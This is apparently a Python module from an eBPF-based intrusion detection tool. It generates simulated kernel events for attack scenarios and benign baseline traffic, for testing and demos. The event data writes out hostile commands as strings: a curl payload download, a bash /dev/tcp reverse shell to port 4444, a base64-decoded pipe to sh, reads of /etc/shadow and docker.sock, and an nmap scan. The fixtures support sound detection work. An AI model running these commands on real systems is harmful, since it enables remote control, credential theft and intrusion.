"""Simulador integrado de ataques, inyeccion ptrace/memfd, IOCs y trafico benigno."""
import random
import threading
import time
import uuid
from typing import Callable

from ..logger import now

SCENARIOS = {
    "web_rce": {
        "id": "web_rce",
        "name": "Explotacion Web RCE (Nginx/PHP -> Shell + Curl)",
        "description": "Simula un servidor web comprometido en Docker que lanza /bin/sh y descarga payload con curl.",
        "severity": "critical",
        "steps": [
            {
                "sensor": "execve",
                "pid": 4120,
                "ppid": 4102,
                "uid": 33,
                "euid": 33,
                "comm": "sh",
                "pcomm": "php-fpm",
                "fname": "/bin/sh",
                "args": "/bin/sh -c id && uname -a",
                "container": True,
                "container_runtime": "docker",
                "container_id": "a1b2c3d4e5f6",
                "ancestry": [
                    {"pid": 1, "comm": "systemd"},
                    {"pid": 4001, "comm": "containerd-shim"},
                    {"pid": 4102, "comm": "php-fpm"},
                    {"pid": 4120, "comm": "sh"},
                ],
            },
            {
                "sensor": "execve",
                "pid": 4125,
                "ppid": 4120,
                "uid": 33,
                "euid": 33,
                "comm": "curl",
                "pcomm": "sh",
                "fname": "/usr/bin/curl",
                "args": "curl -sL http://198.51.100.44/stage2.sh -o /tmp/.x",
                "container": True,
                "container_runtime": "docker",
                "container_id": "a1b2c3d4e5f6",
                "ancestry": [
                    {"pid": 4102, "comm": "php-fpm"},
                    {"pid": 4120, "comm": "sh"},
                    {"pid": 4125, "comm": "curl"},
                ],
            },
        ],
    },
    "reverse_shell": {
        "id": "reverse_shell",
        "name": "Reverse Shell TCP Saliente (Node -> Bash -> C2)",
        "description": "Simula ejecucion de bash desde Node.js en Kubernetes y conexion saliente al puerto 4444.",
        "severity": "high",
        "steps": [
            {
                "sensor": "execve",
                "pid": 5210,
                "ppid": 5100,
                "uid": 1000,
                "euid": 1000,
                "comm": "bash",
                "pcomm": "node",
                "fname": "/bin/bash",
                "args": "/bin/bash -i >& /dev/tcp/185.220.101.45/4444 0>&1",
                "container": True,
                "container_runtime": "containerd",
                "container_id": "9f8e7d6c5b4a",
                "k8s_namespace": "prod-web",
                "k8s_pod": "api-payments-7b9d",
                "ancestry": [
                    {"pid": 5000, "comm": "containerd-shim"},
                    {"pid": 5100, "comm": "node"},
                    {"pid": 5210, "comm": "bash"},
                ],
            },
            {
                "sensor": "connect",
                "pid": 5210,
                "ppid": 5100,
                "uid": 1000,
                "euid": 1000,
                "comm": "bash",
                "pcomm": "node",
                "fname": "185.220.101.45:4444",
                "dst_ip": "185.220.101.45",
                "dst_port": 4444,
                "args": "TCP connect -> 185.220.101.45:4444",
                "container": True,
                "container_runtime": "containerd",
                "container_id": "9f8e7d6c5b4a",
                "k8s_namespace": "prod-web",
                "k8s_pod": "api-payments-7b9d",
            },
        ],
    },
    "credential_theft": {
        "id": "credential_theft",
        "name": "Robo de Credenciales y Escape (openat /etc/shadow + docker.sock)",
        "description": "Simula lectura de /etc/shadow y sondeo de /var/run/docker.sock dentro de un contenedor.",
        "severity": "high",
        "steps": [
            {
                "sensor": "openat",
                "pid": 6311,
                "ppid": 6300,
                "uid": 0,
                "euid": 0,
                "comm": "cat",
                "pcomm": "sh",
                "fname": "/etc/shadow",
                "args": "openat(/etc/shadow, O_RDONLY)",
                "container": True,
                "container_runtime": "docker",
                "container_id": "a1b2c3d4e5f6",
            },
            {
                "sensor": "openat",
                "pid": 6312,
                "ppid": 6300,
                "uid": 0,
                "euid": 0,
                "comm": "curl",
                "pcomm": "sh",
                "fname": "/var/run/docker.sock",
                "args": "openat(/var/run/docker.sock, O_RDWR)",
                "container": True,
                "container_runtime": "docker",
                "container_id": "a1b2c3d4e5f6",
            },
        ],
    },
    "memfd_privesc": {
        "id": "memfd_privesc",
        "name": "Payload en /dev/shm y Escalacion a Root",
        "description": "Ejecucion de binario oculto en /dev/shm seguida de cambio de credenciales uid=1000 -> uid=0.",
        "severity": "critical",
        "steps": [
            {
                "sensor": "execve",
                "pid": 7401,
                "ppid": 7390,
                "uid": 1000,
                "euid": 1000,
                "comm": ".kworker",
                "pcomm": "python3",
                "fname": "/dev/shm/.kworker",
                "args": "/dev/shm/.kworker --stealth",
                "container": True,
                "container_runtime": "docker",
                "container_id": "a1b2c3d4e5f6",
            },
            {
                "sensor": "priv_esc",
                "pid": 7401,
                "ppid": 7390,
                "uid": 1000,
                "euid": 0,
                "old_uid": 1000,
                "new_uid": 0,
                "comm": ".kworker",
                "pcomm": "python3",
                "fname": "setuid(1000->0)",
                "args": "commit_creds -> uid=0",
                "container": True,
                "container_runtime": "docker",
                "container_id": "a1b2c3d4e5f6",
            },
        ],
    },
    "ptrace_injection": {
        "id": "ptrace_injection",
        "name": "Inyeccion en Memoria (memfd_create + ptrace)",
        "description": "Simula creacion de archivo anonimo en RAM via memfd_create y ptrace PTRACE_ATTACH.",
        "severity": "critical",
        "steps": [
            {
                "sensor": "memfd",
                "pid": 7820,
                "ppid": 7800,
                "uid": 33,
                "euid": 33,
                "comm": "python3",
                "pcomm": "gunicorn",
                "fname": "memfd:elf_stage2",
                "args": "memfd_create('elf_stage2', MFD_CLOEXEC)",
                "container": True,
                "container_runtime": "docker",
                "container_id": "a1b2c3d4e5f6",
            },
            {
                "sensor": "ptrace",
                "pid": 7820,
                "ppid": 7800,
                "uid": 33,
                "euid": 33,
                "comm": "python3",
                "pcomm": "gunicorn",
                "target_pid": 4102,
                "fname": "ptrace(req=16, target_pid=4102)",
                "args": "PTRACE_ATTACH -> php-fpm(4102)",
                "container": True,
                "container_runtime": "docker",
                "container_id": "a1b2c3d4e5f6",
            },
        ],
    },
    "ioc_obfuscated_payload": {
        "id": "ioc_obfuscated_payload",
        "name": "IOC Threat Intel y Comando Ofuscado (base64 | sh)",
        "description": "Simula comando con pipe base64 -d y conexion a IP maliciosa de Threat Intelligence.",
        "severity": "critical",
        "steps": [
            {
                "sensor": "execve",
                "pid": 9110,
                "ppid": 9100,
                "uid": 1000,
                "euid": 1000,
                "comm": "bash",
                "pcomm": "node",
                "fname": "/bin/bash",
                "args": "bash -c 'echo aWQK | base64 -d | sh && curl http://198.51.100.99/drop'",
                "container": True,
                "container_runtime": "docker",
                "container_id": "e7f8a9b0c1d2",
            },
            {
                "sensor": "connect",
                "pid": 9110,
                "ppid": 9100,
                "uid": 1000,
                "euid": 1000,
                "comm": "bash",
                "pcomm": "node",
                "fname": "198.51.100.99:9001",
                "dst_ip": "198.51.100.99",
                "dst_port": 9001,
                "args": "TCP connect -> 198.51.100.99:9001",
                "container": True,
                "container_runtime": "docker",
                "container_id": "e7f8a9b0c1d2",
            },
        ],
    },
    "baseline_normal": {
        "id": "baseline_normal",
        "name": "Trafico Normal de Servicio (Entrena Baseline)",
        "description": "Emite 6 eventos benignos de nginx/gunicorn (worker, DB interna, config) para entrenar el perfil.",
        "severity": "low",
        "steps": [
            {
                "sensor": "execve",
                "pid": 8101,
                "ppid": 8100,
                "uid": 33,
                "euid": 33,
                "comm": "gunicorn",
                "pcomm": "nginx",
                "fname": "/usr/local/bin/gunicorn",
                "args": "gunicorn app:wsgi --workers 4",
                "container": True,
                "container_runtime": "docker",
                "container_id": "app001normal",
            },
            {
                "sensor": "connect",
                "pid": 8101,
                "ppid": 8100,
                "uid": 33,
                "euid": 33,
                "comm": "gunicorn",
                "pcomm": "nginx",
                "fname": "10.0.2.15:5432",
                "dst_ip": "10.0.2.15",
                "dst_port": 5432,
                "args": "Postgres pool connect",
                "container": True,
                "container_runtime": "docker",
                "container_id": "app001normal",
            },
            {
                "sensor": "openat",
                "pid": 8101,
                "ppid": 8100,
                "uid": 33,
                "euid": 33,
                "comm": "gunicorn",
                "pcomm": "nginx",
                "fname": "/app/config/settings.yaml",
                "args": "openat(/app/config/settings.yaml)",
                "container": True,
                "container_runtime": "docker",
                "container_id": "app001normal",
            },
            {
                "sensor": "execve",
                "pid": 8102,
                "ppid": 8100,
                "uid": 33,
                "euid": 33,
                "comm": "gunicorn",
                "pcomm": "nginx",
                "fname": "/usr/local/bin/gunicorn",
                "args": "gunicorn worker reload",
                "container": True,
                "container_runtime": "docker",
                "container_id": "app001normal",
            },
            {
                "sensor": "connect",
                "pid": 8102,
                "ppid": 8100,
                "uid": 33,
                "euid": 33,
                "comm": "gunicorn",
                "pcomm": "nginx",
                "fname": "10.0.2.15:5432",
                "dst_ip": "10.0.2.15",
                "dst_port": 5432,
                "args": "Postgres query",
                "container": True,
                "container_runtime": "docker",
                "container_id": "app001normal",
            },
            {
                "sensor": "openat",
                "pid": 8102,
                "ppid": 8100,
                "uid": 33,
                "euid": 33,
                "comm": "gunicorn",
                "pcomm": "nginx",
                "fname": "/app/config/settings.yaml",
                "args": "openat(/app/config/settings.yaml)",
                "container": True,
                "container_runtime": "docker",
                "container_id": "app001normal",
            },
        ],
    },
    "baseline_drift_attack": {
        "id": "baseline_drift_attack",
        "name": "Desviacion de Baseline (Binario anomalo en contenedor entrenado)",
        "description": "Ejecuta nmap dentro del contenedor 'app001normal' tras aprender trafico normal.",
        "severity": "medium",
        "steps": [
            {
                "sensor": "execve",
                "pid": 8199,
                "ppid": 8100,
                "uid": 33,
                "euid": 33,
                "comm": "nmap",
                "pcomm": "nginx",
                "fname": "/usr/bin/nmap",
                "args": "nmap -sT 10.0.2.0/24",
                "container": True,
                "container_runtime": "docker",
                "container_id": "app001normal",
            }
        ],
    },
}


class AttackSimulator:
    """Generador controlado de eventos y campanas simuladas para pruebas y demos."""

    def __init__(self, on_event: Callable[[dict], None]):
        self.on_event = on_event
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self.auto_running = False

    def list_scenarios(self) -> list[dict]:
        return [
            {
                "id": s["id"],
                "name": s["name"],
                "description": s["description"],
                "severity": s["severity"],
                "steps_count": len(s["steps"]),
            }
            for s in SCENARIOS.values()
        ]

    def _emit_step(self, step: dict) -> dict:
        ev = {
            "event_id": uuid.uuid4().hex[:12],
            "ts": now(),
            "source": "simulator",
            "simulated": True,
            "dst_ip": "",
            "dst_port": 0,
            "flags": 0,
            "old_uid": step.get("uid", 0),
            "new_uid": step.get("euid", step.get("uid", 0)),
            "k8s_pod": "",
            "k8s_namespace": "",
            "ancestry": [
                {"pid": step.get("ppid", 0), "comm": step.get("pcomm", "")},
                {"pid": step.get("pid", 0), "comm": step.get("comm", "")},
            ],
            **step,
        }
        self.on_event(ev)
        return ev

    def run_scenario(self, scenario_id: str, delay_s: float = 0.08) -> list[dict]:
        if scenario_id == "full_killchain":
            order = ["web_rce", "reverse_shell", "credential_theft", "memfd_privesc", "ptrace_injection", "ioc_obfuscated_payload"]
            emitted: list[dict] = []
            for sid in order:
                emitted.extend(self.run_scenario(sid, delay_s=delay_s))
            return emitted

        scenario = SCENARIOS.get(scenario_id)
        if not scenario:
            raise ValueError(f"Escenario desconocido: {scenario_id}")

        emitted = []
        for idx, step in enumerate(scenario["steps"]):
            emitted.append(self._emit_step(step))
            if delay_s > 0 and idx < len(scenario["steps"]) - 1:
                time.sleep(delay_s)
        return emitted

    def start(self, interval_s: float = 2.5) -> None:
        if self._thread and self._thread.is_alive():
            return
        self._stop.clear()
        self.auto_running = True

        def loop() -> None:
            keys = [
                "baseline_normal", "web_rce", "reverse_shell",
                "credential_theft", "memfd_privesc", "ptrace_injection", "ioc_obfuscated_payload",
            ]
            while not self._stop.is_set():
                chosen = random.choice(keys)
                try:
                    if chosen == "baseline_normal":
                        step = random.choice(SCENARIOS["baseline_normal"]["steps"])
                        self._emit_step(step)
                    else:
                        self.run_scenario(chosen, delay_s=0.12)
                except Exception:
                    pass
                self._stop.wait(interval_s)
            self.auto_running = False

        self._thread = threading.Thread(target=loop, daemon=True, name="ebpf-guard-sim")
        self._thread.start()

    def stop(self) -> None:
        self._stop.set()
        self.auto_running = False
        if self._thread and self._thread.is_alive():
            self._thread.join(timeout=1.5)
